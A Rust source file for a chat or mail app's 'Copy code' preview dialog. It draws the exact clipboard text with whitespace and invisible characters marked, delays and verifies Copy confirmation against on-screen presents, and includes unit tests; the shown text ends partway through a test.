//! The Copy code preview (v32-copycode): a message's Copy code button opens this dialog, drawn by
//! the window (never by the WebView, which is parked under it as under any popup). It shows the
//! exact text Copy writes (`code_preview::Preview`): monospace, scrollable both ways, line
//! numbers beside it, white space and invisible characters marked, the line count, and a warning
//! when anything is marked. Cancel starts focused. Tab moves focus to Copy, then Enter or Space
//! writes `Preview::text` byte for byte. Ctrl+C works while the dialog owns the keyboard.
//!
//! Placement is measured, not counted: every segment is measured once in the code's font
//! ([`Laid`]), so a character wider than its column count (an emoji drawn by a fallback font, a
//! wide script) moves what follows it, the scroll range and the `›` mark with it. Each segment is
//! drawn clipped to its own box in its row's band, so nothing (stacked combining marks, a tall
//! ligature) paints over another line or a mark.
//!
//! Copy waits for two verified presents and the system's double-click interval.
//! Queued input and releases without a fresh press cannot confirm Copy.
use crate::ui::tokens as tk;
use crate::code_preview::{Look, Preview};
use mdshared_ui::gfx::{Face, Painter, Rect};
use mdshared_ui::host::{Button, Presented};
use std::time::{Duration, Instant};
use mdshared_ui::keys::{KeyName, Mods};
use mdshared_ui::scrollarea::{self, ScrollArea};
use mdshared_ui::theme::Palette;
use mdshared_ui::{overlay, scroll};

/// The code's text size and line pitch.
pub const FONT: f32 = 13.0;
pub const LINE_H: f32 = 20.0;
const TITLE: &str = "Copy this code?";
const PRESENT_FAILURE_LIMIT: u8 = 3;
const PRESENT_FAILURE: &str = "Can't confirm the preview is on screen";
const LEGEND: &str = "\u{2192} tab   \u{b7} space at a line end   \u{2039}U+\u{2026}\u{203a} invisible character   \u{2039}40 spaces\u{203a} long blank run   \u{21b5} final line break";

/// A button of the dialog.
#[derive(Clone, Copy, Debug, PartialEq, Eq)]
pub enum Hit { Cancel, Copy }

/// What the reader chose.
#[derive(Clone, Copy, Debug, PartialEq, Eq)]
pub enum Answer { Copy, Cancel }

/// Where the dialog's parts were drawn last.
#[derive(Clone, Copy, Debug, Default, PartialEq)]
pub struct Geo {
    pub card: Rect,
    /// The framed box holding the gutter and the code.
    pub frame: Rect,
    pub gutter: Rect,
    /// The scrolling code area.
    pub code: Rect,
    pub cancel: Rect,
    pub copy: Rect,
}

/// A scrollbar thumb being dragged: which bar, and where on the thumb it was taken.
#[derive(Clone, Copy, Debug, PartialEq)]
struct Drag { down: bool, grab: f32 }

/// Where every segment of every row is, measured in the code's font: `(x, width)` per segment
/// (x from the text's start), each row's width and the widest.
#[derive(Clone, Debug, Default, PartialEq)]
pub struct Laid {
    pub segs: Vec<Vec<(f32, f32)>>,
    pub rows: Vec<f32>,
    pub widest: f32,
}

/// The left padding of the code inside its box.
const LEFT: f32 = 12.0;

/// Measures the segments and places tab stops on that measured horizontal axis.
fn lay(p: &mut Painter, preview: &Preview, cell: f32, show_points: bool) -> Laid {
    let mut known = std::collections::HashMap::new();
    let mut out = Laid::default();
    // Segment advances are rounded to whole logical pixels. Keep the tab grid on the same
    // axis so rounding at one stop cannot make the next (consecutive) tab almost zero wide.
    let tab_stop = (crate::code_preview::TAB as f32 * cell).round().max(1.0);
    for r in &preview.rows {
        let (mut x, mut v) = (0.0f32, Vec::with_capacity(r.segs.len()));
        for s in &r.segs {
            let w = if s.look == Look::Tab {
                tab_stop - x.rem_euclid(tab_stop)
            } else {
                let with_points = show_points && matches!(s.look, Look::Unicode | Look::AsciiWithMarks);
                let key = (s.text.as_str(), with_points);
                let mut measure = || {
                    let glyph = p.measure(Face::Mono, FONT, &s.text);
                    let points = if with_points {
                        p.measure(Face::Mono, FONT, &s.code_points()).ceil()
                    } else { 0.0 };
                    (glyph, points)
                };
                let (glyph, points) = if s.look != Look::Text || s.text.len() <= 8 { *known.entry(key).or_insert_with(measure) }
                    else { measure() };
                glyph.max(s.width as f32 * cell).ceil() + points
            };
            v.push((x, w));
            x += w;
        }
        out.widest = out.widest.max(x);
        out.rows.push(x);
        out.segs.push(v);
    }
    out
}

pub(crate) fn answer_delay(double_click_ms: u32) -> Duration {
    crate::ui::actions::RISKY_GAP.max(Duration::from_millis(u64::from(double_click_ms) + 150))
}

#[derive(Clone, Copy)]
pub struct InputTime {
    now: Instant,
    /// Windows' original queue timestamp for native input, in wrapping uptime milliseconds.
    tick: Option<u32>,
}

impl InputTime {
    pub fn new(now: Instant, tick: Option<u32>) -> Self { Self { now, tick } }

    pub fn native(now: Instant) -> Self {
        #[cfg(windows)]
        let tick = Some(unsafe { windows::Win32::UI::WindowsAndMessaging::GetMessageTime() } as u32);
        #[cfg(not(windows))]
        let tick = None;
        Self::new(now, tick)
    }

    pub(crate) fn frame(now: Instant) -> Self {
        #[cfg(windows)]
        let tick = Some(unsafe { windows::Win32::System::SystemInformation::GetTickCount() });
        #[cfg(not(windows))]
        let tick = None;
        Self::new(now, tick)
    }

    pub(crate) fn settled_after(self, earlier: Self, delay: Duration) -> bool {
        self.now.saturating_duration_since(earlier.now) >= delay
            && self.queued_elapsed(earlier).is_none_or(|elapsed| i64::from(elapsed) >= delay.as_millis() as i64)
    }

    fn queued_elapsed(self, earlier: Self) -> Option<i32> {
        Some(self.tick?.wrapping_sub(earlier.tick?) as i32)
    }

    fn after(self, earlier: Self) -> bool {
        self.now > earlier.now && self.queued_elapsed(earlier).is_none_or(|elapsed| elapsed > 0)
    }
}

struct CopyReady {
    at: InputTime,
    delay: Duration,
}

/// The open preview.
pub struct CodeDialog {
    pub preview: Preview,
    /// The page had the keyboard when it opened: it gets it back when the dialog closes.
    pub back_to_page: bool,
    /// The card page it came from (a conversation's), else the reader's page.
    pub card: Option<String>,
    pub focus: Hit,
    pub hover: Option<Hit>,
    pub pressed: Option<Hit>,
    pub scroll: ScrollArea,
    /// The width of one column of the code's font (measured when first drawn).
    pub cell: f32,
    pub geo: Option<Geo>,
    /// The segments as measured (on the first draw).
    pub laid: Option<Laid>,
    pub show_points: bool,
    pending_frame: Option<u64>,
    drawn: Option<PreviewDraw>,
    verified_frame: bool,
    failed_checks: u8,
    presented: Option<CopyReady>,
    copy_focus_at: Option<InputTime>,
    pointer_was_outside: bool,
    pointer_entered_copy: bool,
    /// Read in the host's raw callback, before any reduced input is dispatched.
    pub native_input: Option<InputTime>,
    /// The page's show when it opened: the keyboard goes back only to that same page.
    pub show: Option<u64>,
    drag: Option<Drag>,
}

#[derive(Clone, Copy, Debug, PartialEq, Eq)]
enum FrameAction { Wait, Redraw, Confirm }

enum PreviewDraw { Partial, Whole(Option<FrameSample>) }

impl CodeDialog {
    pub fn new(preview: Preview, back_to_page: bool, card: Option<String>) -> CodeDialog {
        CodeDialog { preview, back_to_page, card, focus: Hit::Cancel, hover: None, pressed: None, scroll: ScrollArea::new(), cell: 0.0, geo: None,
            laid: None, show_points: false, pending_frame: None, drawn: None, verified_frame: false, failed_checks: 0, presented: None, copy_focus_at: None,
            pointer_was_outside: false, pointer_entered_copy: false, native_input: None, show: None, drag: None }
    }

    pub fn record_draw(&mut self, p: &mut Painter, damage: Rect, scale: f32, pal: &Palette, background: bool) {
        if self.confirmation_failed() { return; }
        let Some(geo) = self.geo else { return };
        let card = geo.card;
        if damage.right() <= card.x || damage.x >= card.right()
            || damage.bottom() <= card.y || damage.y >= card.bottom() { return; }
        if damage.x > card.x || damage.y > card.y || damage.right() < card.right() || damage.bottom() < card.bottom() {
            self.drawn = Some(PreviewDraw::Partial);
        } else {
            // A background automation window can be covered by another window.
            let sample = (!background).then(|| FrameSample::paint(p, geo, scale, pal.field));
            self.drawn = Some(PreviewDraw::Whole(sample));
        }
    }

    pub fn frame_done(&mut self, report: &Presented, window: &winit::window::Window, pointer: Option<(f32, f32)>) -> bool {
        if report.repeat { return false; }
        // The host reports immediately after this draw, before drawing another frame.
        let verified = self.drawn.take().map(|draw| report.ok && report.on_screen
            && matches!(draw, PreviewDraw::Whole(sample) if sample.as_ref().is_none_or(|sample| sample.verified(window))));
        match self.observe_frame(report.frame, report.ok, report.on_screen, report.repeat, verified) {
            FrameAction::Wait => return false,
            FrameAction::Redraw => return true,
            FrameAction::Confirm => {}
        }
        #[cfg(windows)]
        let (tick, double_click_ms) = unsafe {
            use windows::Win32::{System::SystemInformation::GetTickCount, UI::Input::KeyboardAndMouse::GetDoubleClickTime};
            (Some(GetTickCount()), GetDoubleClickTime())
        };
        #[cfg(not(windows))]
        let (tick, double_click_ms) = (None, 0);
        self.confirm_frame(InputTime::new(Instant::now(), tick), double_click_ms, pointer);
        false
    }

    pub fn wait_for_frame(&mut self, frame: u64) { self.pending_frame = Some(frame); }

    pub fn invalidate_frames(&mut self, next_frame: u64) {
        self.wait_for_frame(next_frame);
        self.verified_frame = false;
        self.presented = None;
        self.copy_focus_at = None;
        self.focus = Hit::Cancel;
        self.pointer_was_outside = false;
        self.pointer_entered_copy = false;
        if self.pressed == Some(Hit::Copy) { self.pressed = None; }
    }

    fn confirmation_failed(&self) -> bool { self.failed_checks >= PRESENT_FAILURE_LIMIT }

    fn observe_frame(&mut self, frame: u64, ok: bool, on_screen: bool, repeat: bool, verified: Option<bool>) -> FrameAction {
        if self.confirmation_failed() || repeat || self.pending_frame.is_some_and(|want| frame < want)
            || (self.pending_frame.is_none() && verified.is_none()) { return FrameAction::Wait; }
        let next = frame.saturating_add(1);
        if !ok || !on_screen || verified != Some(true) {
            self.invalidate_frames(next);
            self.failed_checks += 1;
            // The last redraw paints the disabled Copy button and the error.
            return FrameAction::Redraw;
        }
        if !self.verified_frame {
            self.verified_frame = true;
            self.wait_for_frame(next);
            return FrameAction::Redraw;
        }
        self.failed_checks = 0;
        FrameAction::Confirm
    }

    fn confirm_frame(&mut self, at: InputTime, double_click_ms: u32, pointer: Option<(f32, f32)>) {
        self.pending_frame = None;
        if self.presented.is_none() {
            self.presented = Some(CopyReady { at, delay: answer_delay(double_click_ms) });
            self.pointer_was_outside = self.geo.zip(pointer).is_some_and(|(g, (x, y))| !g.copy.contains(x, y));
        }
        if self.focus == Hit::Copy && self.copy_focus_at.is_none() { self.copy_focus_at = Some(at); }
    }

    fn fresh(&self, input: InputTime) -> bool {
        self.pending_frame.is_none() && self.presented.as_ref().is_some_and(|frame| input.after(frame.at))
    }

    fn settled(&self, input: InputTime, clicks: u32) -> bool {
        clicks == 1 && self.pending_frame.is_none() && self.presented.as_ref().is_some_and(|frame| {
            input.settled_after(frame.at, frame.delay)
        })
    }

    /// The same direct-copy gesture used by Ctrl+C and the automation command.
    fn copy(&self, input: InputTime) -> Option<Answer> {
        self.settled(input, 1).then_some(Answer::Copy)
    }

    /// The owner is the native window's keyboard focus, or the opt-in automation channel.
    pub fn key(&mut self, name: &KeyName, mods: Mods, repeat: bool, input: InputTime, owns_keyboard: bool) -> Option<Answer> {
        match name {
            KeyName::Escape => return Some(Answer::Cancel),
            KeyName::Enter | KeyName::Space if !repeat && !mods.ctrl && !mods.alt => {
                return match self.focus {
                    Hit::Cancel => Some(Answer::Cancel),
                    Hit::Copy if owns_keyboard && self.copy_focus_at.is_some_and(|at| input.after(at)) => self.copy(input),
                    Hit::Copy => None,
                };
            }
            _ if !owns_keyboard => return None,
            KeyName::Enter | KeyName::Space => {}
            KeyName::Char(c) if mods.ctrl && !mods.alt && c.eq_ignore_ascii_case(&'c') && !repeat => {
                return self.copy(input);
            }
            KeyName::Tab if !repeat && !mods.ctrl && !mods.alt => {
                if self.focus == Hit::Cancel && !self.fresh(input) { return None; }
                self.focus = if self.focus == Hit::Copy { Hit::Cancel } else { Hit::Copy };
                self.copy_focus_at = None;
            }
            KeyName::F(2) if !repeat && !mods.ctrl && !mods.alt && self.preview.non_ascii > 0 => {
                self.show_points = !self.show_points;
                self.laid = None;
            }
            k => { self.scroll.key(k.clone(), mods); }
        }
        None
    }

    /// The wheel (the host's sign: positive moves the content down or right).
    pub fn wheel(&mut self, dx: f32, dy: f32) -> bool { self.scroll.wheel(dx as f64, dy as f64, false) }

    /// The pointer moved: the button under it lights, a dragged thumb follows. True: redraw.
    pub fn pointer(&mut self, x: f32, y: f32, input: InputTime) -> bool {
        let Some(g) = self.geo else { return false };
        if let Some(d) = self.drag {
            let (down, across) = self.scroll.bars(g.code);
            let (cw, ch) = self.scroll.content();
            let (vw, vh) = self.scroll.view();
            let (ox, oy) = self.scroll.offset();
            if d.down {
                if let Some((track, thumb)) = down {
                    let to = scroll::offset_for_thumb(track, thumb.h, y - d.grab, ch as f32, vh as f32);
                    return self.scroll.set_offset((ox, to as f64));
                }
            } else if let Some((track, thumb)) = across {
                let to = scroll::offset_for_hthumb(track, thumb.w, x - d.grab, cw as f32, vw as f32);
                return self.scroll.set_offset((to as f64, oy));
            }
            return false;
        }
        let h = hit(&g, x, y);
        if self.fresh(input) {
            self.pointer_was_outside |= h != Some(Hit::Copy);
            self.pointer_entered_copy = h == Some(Hit::Copy) && self.pointer_was_outside;
        }
        let changed = h != self.hover;
        self.hover = h;
        changed
    }

    /// A left press holds Cancel or a verified Copy until release. On a scrollbar it takes the thumb (on the track
    /// it moves the thumb there first). Other buttons do nothing.
    pub fn press(&mut self, x: f32, y: f32, button: Button, clicks: u32, input: InputTime) {
        if button != Button::Left { return; }
        self.lose_press();
        let Some(g) = self.geo else { return };
        if let Some(h) = hit(&g, x, y) {
            if h == Hit::Cancel || (self.settled(input, clicks) && self.pointer_entered_copy) { self.pressed = Some(h); }
            return;
        }
        let (down, across) = self.scroll.bars(g.code);
        let (cw, ch) = self.scroll.content();
        let (vw, vh) = self.scroll.view();
        let (ox, oy) = self.scroll.offset();
        let grow = |t: Rect| t.inset(-3.0);
        if let Some((track, thumb)) = down.filter(|(t, _)| grow(*t).contains(x, y)) {
            let grab = if thumb.contains(x, y) { y - thumb.y } else {
                let to = scroll::offset_for_thumb(track, thumb.h, y - thumb.h / 2.0, ch as f32, vh as f32);
                self.scroll.set_offset((ox, to as f64));
                thumb.h / 2.0
            };
            self.drag = Some(Drag { down: true, grab });
        } else if let Some((track, thumb)) = across.filter(|(t, _)| grow(*t).contains(x, y)) {
            let grab = if thumb.contains(x, y) { x - thumb.x } else {
                let to = scroll::offset_for_hthumb(track, thumb.w, x - thumb.w / 2.0, cw as f32, vw as f32);
                self.scroll.set_offset((to as f64, oy));
                thumb.w / 2.0
            };
            self.drag = Some(Drag { down: false, grab });
        }
    }

    /// A release: the button it was pressed on, if it is still over it, answers.
    pub fn release(&mut self, x: f32, y: f32, button: Button, input: InputTime) -> Option<Answer> {
        if button != Button::Left { return None; }
        self.drag = None;
        let p = self.pressed.take()?;
        let g = self.geo?;
        if hit(&g, x, y) != Some(p) { return None; }
        if p == Hit::Cancel { Some(Answer::Cancel) } else { self.copy(input) }
    }

    pub fn lose_press(&mut self) {
        self.drag = None;
        self.pressed = None;
    }

    /// Draws the dialog over the window `win` (backdrop, card, text, buttons). `hc`: high or
    /// more contrast (the system's, or Settings > Accessibility > Contrast): marks and the
    /// muted lines in the text colour, framed instead of only tinted.
    pub fn draw(&mut self, p: &mut Painter, pal: &Palette, win: Rect, hc: bool) {
        let muted = if hc { pal.text } else { pal.muted };
        if self.cell <= 0.0 { self.cell = p.measure(Face::Mono, FONT, "0").max(1.0); }
        let warning = self.preview.warning();
        // the mockup's card (docs/mockups/mail-code-preview.html): 760 x 520, smaller in a smaller window
        let cw = (win.w - 48.0).clamp(320.0, 760.0);
        let ch = (win.h - 48.0).clamp(280.0, 520.0);
        // Copy puts text on the clipboard: Cancel is the accent and the keyboard starts on it
        let dlg = copy_dialog(cw, ch);
        let look = super::dialog::Look { disabled: 0,
            hover: self.hover.map(|h| if h == Hit::Copy { 1 } else { 0 }),
            pressed: self.pressed.map(|h| if h == Hit::Copy { 1 } else { 0 }),
            focus: Some(if self.focus == Hit::Copy { 1 } else { 0 }),
        };
        let look = super::dialog::Look { disabled: u32::from(self.confirmation_failed()) << 1, ..look };
        let (fr, _) = dlg.frame(p, pal, win, super::metrics::Metrics::DEFAULT.text, look, 1.0, super::kit::key("code-dialog"));
        let (card, foot) = (fr.card, fr.foot);
        let (cancel, copy) = (fr.buttons[0], fr.buttons[1]);
        let pad = overlay::DIALOG_PAD;
        let x = card.x + pad;
        let w = card.w - 2.0 * pad;
        let failed = self.confirmation_failed();
        let summary = self.preview.summary();
        let summary = if failed { format!("{PRESENT_FAILURE}\n{summary}") } else { summary };
        let summary_h = p.paragraph_height(Face::Ui, tk::TEXT, w, &summary);
        p.paragraph(Face::Ui, tk::TEXT, x, card.y + 60.0 - 8.0, w, &summary, if failed { pal.text } else { muted });
        let mut y = card.y + 76.0 + (summary_h - 16.0).max(0.0);
        if let Some(text) = &warning {
            // wrapped, never cut: the band grows with it
            let th = p.paragraph_height(Face::Semibold, tk::TEXT_SECONDARY, w - 20.0, text);
            let r = Rect::new(x, y, w, (th + 12.0).max(28.0).round());
            if hc { p.frame(r, tk::RADIUS, pal.warn_bg, pal.text); } else { p.rbox(r, tk::RADIUS, pal.warn_bg); }
            p.paragraph(Face::Semibold, tk::TEXT_SECONDARY, r.x + 10.0, r.y + (r.h - th) / 2.0, r.w - 20.0, text, pal.text);
            y += r.h + 8.0;
        }
        let legend = if self.preview.non_ascii == 0 { LEGEND.into() } else {
            let toggle = if self.show_points { "Hide" } else { "Show" };
            format!("{LEGEND}\nPlain underline for ASCII with combining marks   F2 {toggle} code points")
        };
        let legend_h = p.paragraph_height(Face::Ui, tk::TEXT_SMALL, w, &legend);
        p.paragraph(Face::Ui, tk::TEXT_SMALL, x, y, w, &legend, muted);
        y += legend_h.max(16.0) + 6.0;
        let frame = Rect::new(x, y, w, (foot.y - 16.0 - y).max(LINE_H * 2.0));
        p.frame(frame, tk::RADIUS_CARD, pal.field, if hc { pal.text } else { pal.line });
        let digits = self.preview.rows.last().map(|r| r.last).unwrap_or(1).to_string().len().max(2);
        let gw = (digits as f32 * self.cell + 20.0).round();
        let gutter = Rect::new(frame.x + 1.0, frame.y + 1.0, gw, frame.h - 2.0);
        p.fill(Rect::new(gutter.right(), gutter.y, 1.0, gutter.h), pal.line);
        let code = Rect::new(gutter.right() + 1.0, frame.y + 1.0, frame.right() - 1.0 - gutter.right() - 1.0, frame.h - 2.0);
        // the content: the widest row as measured, a little room around the text
        if self.laid.is_none() { self.laid = Some(lay(p, &self.preview, self.cell, self.show_points)); }
        let laid = self.laid.take().unwrap_or_default();
        let content_w = laid.widest + 2.0 * LEFT;
        let content_h = self.preview.rows.len() as f32 * LINE_H + 12.0;
        self.scroll.set_view((code.w as f64, code.h as f64));
        self.scroll.set_content((content_w as f64, content_h as f64));
        let (ox, oy) = self.scroll.offset();
        let (ox, oy) = (ox as f32, oy as f32);
        let first = ((oy - 6.0) / LINE_H).floor().max(0.0) as usize;
        let last = (((oy + code.h) / LINE_H).ceil() as usize + 1).min(self.preview.rows.len());
        // the gutter's line numbers (a folded stretch of blank lines names its first and last)
        let gclip = p.clip(gutter);
        for i in first..last {
            let r = &self.preview.rows[i];
            let cy = gutter.y + 6.0 + i as f32 * LINE_H - oy + LINE_H / 2.0;
            let n = if r.first == r.last { r.first.to_string() } else { format!("{}\u{2013}{}", r.first, r.last) };
            let size = if r.first == r.last { FONT } else { 11.0 };
            p.text_right(Face::Mono, size, gutter.right() - 8.0, cy, &n, muted);
        }
        p.restore(gclip);
        let saved = self.scroll.scrolled(p, code);
        for i in first..last {
            let r = &self.preview.rows[i];
            let band = 6.0 + i as f32 * LINE_H;
            let cy = band + LINE_H / 2.0;
            for (s, &(sx, sw)) in r.segs.iter().zip(&laid.segs[i]) {
                let sx = LEFT + sx;
                if sx + sw < ox || sx > ox + code.w { continue; }
                // each segment inside its own box in its row's band
                let clip = p.clip(Rect::new(sx, band, sw, LINE_H));
                match s.look {
                    Look::Text => { p.text(Face::Mono, FONT, sx, cy, &s.text, pal.text, f32::INFINITY); }
                    Look::Unicode | Look::AsciiWithMarks => {
                        let glyph_w = if self.show_points { p.measure(Face::Mono, FONT, &s.text).max(s.width as f32 * self.cell).ceil() }
                            else { sw };
                        let mark_w = (glyph_w - 1.0).max(1.0);
                        if s.look == Look::AsciiWithMarks {
                            let ink = if hc { pal.text } else if pal.dark { mdshared_ui::theme::DARK.accent }
                                else { mdshared_ui::theme::LIGHT.accent };
                            p.fill(Rect::new(sx, cy + 7.0, mark_w, 2.0), ink);
                        } else {
                            p.fill_a(Rect::new(sx, cy - 8.0, mark_w, 16.0), pal.accent, if pal.dark { 0.24 } else { 0.16 });
                            if hc { p.fill(Rect::new(sx, cy + 7.0, mark_w, 1.0), pal.text); }
                        }
                        p.text(Face::Mono, FONT, sx, cy, &s.text, pal.text, f32::INFINITY);
                        if self.show_points {
                            p.text(Face::Mono, FONT, sx + glyph_w, cy, &s.code_points(), muted, f32::INFINITY);
                        }
                    }
                    Look::Space | Look::Tab => {
                        // in high contrast a white-space mark is boxed, so a typed "→" or "·" differs
                        if hc { p.frame(Rect::new(sx, cy - 8.0, sw, 16.0), tk::RADIUS_XS, pal.field, pal.text); }
                        if s.look == Look::Tab && sw < self.cell {
                            p.fill(Rect::new(sx, cy - 0.5, sw, 1.0), muted);
                        } else {
                            p.text(Face::Mono, FONT, sx, cy, &s.text, muted, f32::INFINITY);
                        }
                    }
                    Look::Hidden => {
                        let r = Rect::new(sx, cy - 8.0, sw, 16.0);
                        if hc { p.frame(r, tk::RADIUS_XS, pal.warn_bg, pal.text); } else { p.rbox(r, tk::RADIUS_XS, pal.warn_bg); }
                        p.text(Face::Mono, FONT, sx, cy, &s.text, if hc { pal.text } else { pal.warn }, f32::INFINITY);
                    }
                }
                p.restore(clip);
            }
        }
        saved.restore(p);
        // rows that go on past either edge of the view say so at that edge
        let rclip = p.clip(code);
        for i in first..last {
            let r = &self.preview.rows[i];
            let cy = code.y + 6.0 + i as f32 * LINE_H - oy + LINE_H / 2.0;
            let right = LEFT + laid.rows[i] - ox;
            if right > code.w - 4.0 {
                let m = Rect::new(code.right() - 16.0, cy - 9.0, 14.0, 18.0);
                p.rbox(m, tk::RADIUS_XS, pal.accent);
                p.text_center(Face::Semibold, tk::TEXT, m, "\u{203a}", pal.on_accent);
            }
            if ox > 4.0 && !r.segs.is_empty() {
                let m = Rect::new(code.x + 2.0, cy - 9.0, 14.0, 18.0);
                p.rbox(m, tk::RADIUS_XS, pal.accent);
                p.text_center(Face::Semibold, tk::TEXT, m, "\u{2039}", pal.on_accent);
            }
        }
        p.restore(rclip);
        self.laid = Some(laid);
        scrollarea::draw_bars(p, pal, code, &self.scroll, self.drag.is_some());
        if !failed {
            p.text(Face::Ui, tk::TEXT_SMALL, x, foot.y + overlay::DIALOG_FOOTER / 2.0,
                "Copy puts exactly this text on the clipboard.", muted, (cancel.x - 12.0 - x).max(0.0));
        }
        dlg.finish(p, pal, &fr);
        self.geo = Some(Geo { card, frame, gutter, code, cancel, copy });
    }
}

/// Copy code's preview as a dialog of the builder, `cw` by `ch`: Copy puts text on the clipboard,
/// so Cancel is the accent and the keyboard starts on it.
pub(super) fn copy_dialog(cw: f32, ch: f32) -> super::dialog::Dialog {
    super::confirm::dialog(TITLE, "", "Copy", super::confirm::Tone::Careful).width(cw).content(ch - 56.0 - 20.0 - overlay::DIALOG_FOOTER)
}

#[cfg(windows)]
fn hwnd(window: &winit::window::Window) -> Option<windows::Win32::Foundation::HWND> {
    use winit::raw_window_handle::{HasWindowHandle, RawWindowHandle};
    let RawWindowHandle::Win32(handle) = window.window_handle().ok()?.as_raw() else { return None };
    Some(windows::Win32::Foundation::HWND(handle.hwnd.get() as *mut _))
}

pub fn native_keyboard(window: &winit::window::Window) -> bool {
    #[cfg(windows)]
    { hwnd(window).is_some_and(|parent| unsafe { windows::Win32::UI::Input::KeyboardAndMouse::GetFocus() == parent }) }
    #[cfg(not(windows))]
    { window.has_focus() }
}

pub fn native_pointer(window: &winit::window::Window, scale: f32) -> Option<(f32, f32)> {
    #[cfg(windows)]
    {
        use windows::Win32::{Foundation::POINT, Graphics::Gdi::ScreenToClient, UI::WindowsAndMessaging::GetCursorPos};
        let mut pt = POINT::default();
        let hwnd = hwnd(window)?;
        unsafe { GetCursorPos(&mut pt).ok()?; if !ScreenToClient(hwnd, &mut pt).as_bool() { return None; } }
        Some((pt.x as f32 / scale, pt.y as f32 / scale))
    }
    #[cfg(not(windows))]
    { let _ = (window, scale); None }
}

/// Softbuffer may report success without checking BitBlt. A changing sample in the opaque
/// code box verifies that the current blit reached the Win32 client surface.
pub(crate) struct FrameSample {
    #[cfg(windows)]
    pixel: (i32, i32),
    #[cfg(windows)]
    color: [u8; 3],
}

impl FrameSample {
    fn paint(p: &mut Painter, geo: Geo, scale: f32, field: [u8; 3]) -> Self {
        Self::paint_at(p, geo.gutter.x + 4.0, geo.gutter.bottom() - 4.0, scale, field)
    }

    pub(crate) fn paint_at(p: &mut Painter, x: f32, y: f32, scale: f32, field: [u8; 3]) -> Self {
        #[cfg(windows)]
        {
            use std::sync::atomic::{AtomicU32, Ordering};
            static NEXT: AtomicU32 = AtomicU32::new(0);
            let n = NEXT.fetch_add(1, Ordering::Relaxed);
            let color = [field[0] ^ ((n & 7) + 1) as u8, field[1] ^ ((n >> 3) & 15) as u8,
                field[2] ^ ((n >> 7) & 15) as u8];
            let x = (x * scale).round();
            let y = (y * scale).round();
            p.fill(Rect::new((x - 1.0) / scale, (y - 1.0) / scale, 3.0 / scale, 3.0 / scale), color);
            Self { pixel: (x as i32, y as i32), color }
        }
        #[cfg(not(windows))]
        { let _ = (p, x, y, scale, field); Self {} }
    }

    pub(crate) fn verified(&self, window: &winit::window::Window) -> bool {
        #[cfg(windows)]
        {
            use windows::Win32::{Foundation::POINT, Graphics::Gdi::{ClientToScreen, GetDC, GetPixel, ReleaseDC},
                UI::WindowsAndMessaging::{IsIconic, IsWindowVisible, WindowFromPoint}};
            let Some(hwnd) = hwnd(window) else { return false };
            unsafe {
                if IsIconic(hwnd).as_bool() || !IsWindowVisible(hwnd).as_bool() { return false; }
                let mut screen = POINT { x: self.pixel.0, y: self.pixel.1 };
                if !ClientToScreen(hwnd, &mut screen).as_bool() || WindowFromPoint(screen) != hwnd { return false; }
                let dc = GetDC(Some(hwnd));
                if dc.is_invalid() { return false; }
                let sample = GetPixel(dc, self.pixel.0, self.pixel.1).0;
                ReleaseDC(Some(hwnd), dc);
                let [r, g, b] = self.color.map(u32::from);
                sample == (r | (g << 8) | (b << 16))
            }
        }
        #[cfg(not(windows))]
        { let _ = window; true }
    }
}

fn hit(g: &Geo, x: f32, y: f32) -> Option<Hit> {
    if g.copy.contains(x, y) { Some(Hit::Copy) } else if g.cancel.contains(x, y) { Some(Hit::Cancel) } else { None }
}

#[cfg(test)]
mod tests {
    use super::*;
    use crate::code_preview::preview;
    fn arm(d: &mut CodeDialog, at: InputTime, double_click_ms: u32, cursor: (f32, f32)) {
        d.wait_for_frame(1);
        assert_eq!(d.observe_frame(1, true, true, false, Some(true)), FrameAction::Redraw);
        assert_eq!(d.observe_frame(2, true, true, false, Some(true)), FrameAction::Confirm);
        d.confirm_frame(at, double_click_ms, Some(cursor));
    }

    fn dialog(text: &str) -> CodeDialog {
        let mut d = CodeDialog::new(preview(text.into()).unwrap(), false, None);
        arm(&mut d, InputTime::new(Instant::now(), None), 500, (0.0, 0.0));
        d
    }

    fn later(d: &CodeDialog) -> InputTime {
        InputTime::new(d.presented.as_ref().unwrap().at.now + Duration::from_secs(2), None)
    }

    #[test]
    fn keyboard_copy_requires_a_fresh_key_after_tab_focused_copy_visibly() {
        let mut d = dialog("echo hi");
        let (none, t) = (Mods::default(), later(&d));
        assert_eq!(d.focus, Hit::Cancel);
        for key in [KeyName::Enter, KeyName::Space, KeyName::Escape] {
            assert_eq!(d.key(&key, none, false, t, true), Some(Answer::Cancel));
        }
        assert_eq!(d.key(&KeyName::Tab, none, true, t, true), None);
        assert_eq!(d.focus, Hit::Cancel);
        assert_eq!(d.key(&KeyName::Tab, none, false, t, true), None);
        assert_eq!(d.focus, Hit::Copy);
        assert_eq!(d.key(&KeyName::Enter, none, false, t, true), None);
        let drawn = InputTime::new(t.now + Duration::from_millis(20), Some(5000));
        d.wait_for_frame(3);
        assert_eq!(d.observe_frame(3, true, true, false, Some(true)), FrameAction::Confirm);
        d.confirm_frame(drawn, 500, Some((0.0, 0.0)));
        let next = drawn.now + Duration::from_millis(20);
        let queued = InputTime::new(next, Some(4999));
        let fresh = InputTime::new(next, Some(5020));
        assert_eq!(d.key(&KeyName::Enter, none, false, queued, true), None);
        assert_eq!(d.key(&KeyName::Enter, none, true, fresh, true), None);
        assert_eq!(d.key(&KeyName::Enter, none, false, fresh, false), None);
        assert_eq!(d.key(&KeyName::Space, none, false, fresh, true), Some(Answer::Copy));
    }

    #[test]
    fn the_confirmation_delay_has_a_600_ms_floor() {
        let mut d = dialog("echo hi");
        let none = Mods::default();
        assert_eq!(answer_delay(100), Duration::from_millis(600));
        assert_eq!(answer_delay(900), Duration::from_millis(1050));
        let soon = InputTime::new(d.presented.as_ref().unwrap().at.now + Duration::from_millis(300), None);
        assert_eq!(d.key(&KeyName::Char('c'), Mods { ctrl: true, ..none }, false, soon, true), None);
        assert_eq!(d.key(&KeyName::Escape, none, false, soon, true), Some(Answer::Cancel));
        d.geo = Some(Geo { copy: Rect::new(60.0, 0.0, 50.0, 30.0), ..Geo::default() });
        d.pointer(0.0, 0.0, soon);
        d.pointer(70.0, 10.0, soon);
        d.press(70.0, 10.0, Button::Left, 1, soon);
        assert_eq!(d.release(70.0, 10.0, Button::Left, soon), None, "a press too soon after it showed");
    }

    #[test]
    fn a_slow_first_frame_and_queued_keys_do_not_confirm() {
        let mut d = CodeDialog::new(preview("x".into()).unwrap(), false, None);
        let shown = Instant::now() + Duration::from_secs(4);
        let dispatch = shown + Duration::from_secs(3);
        let ctrl = Mods { ctrl: true, ..Mods::default() };
